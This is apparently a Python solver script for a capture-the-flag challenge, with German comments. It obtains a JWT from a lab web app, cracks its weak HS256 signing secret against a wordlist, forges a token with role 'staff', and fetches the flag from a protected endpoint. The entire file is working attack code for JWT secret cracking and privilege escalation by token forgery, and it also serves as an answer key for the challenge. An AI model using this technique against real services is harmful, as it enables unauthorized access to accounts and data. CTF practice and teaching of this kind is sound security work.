#!/usr/bin/env python3
"""c06: JWT mit schwachem Secret. Token holen -> Secret per Wordlist knacken ->
Token mit role=staff faelschen -> /api/staff/summary liefert die Flag.
Spieler nutzen dafuer z. B. jwt_tool oder hashcat -m 16500 mit rockyou."""
import re, sys, uuid, jwt, requests
def _try(token, secret):
    try:
        jwt.decode(token, secret, algorithms=["HS256"]); return True
    except jwt.InvalidTokenError:
        return False


BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"

s = requests.Session()
s.post(f"{BASE}/register", data={"name": "Solver", "email": f"jwt-{uuid.uuid4().hex[:8]}@mail.test", "password": "solver123"})
token = s.get(f"{BASE}/api/token").json()["token"]

# Secret knacken (hier Mini-Wordlist; im CTF: rockyou.txt)
wordlist = ["123456", "password", "qwerty", "admin", "letmein", "dragon", "secret"]
secret = next(w for w in wordlist if _try(token, w))

forged = jwt.encode({"uid": 1, "name": "ops", "role": "staff"}, secret, algorithm="HS256")
r = s.get(f"{BASE}/api/staff/summary", headers={"Authorization": f"Bearer {forged}"})
print(r.json()["flag"])
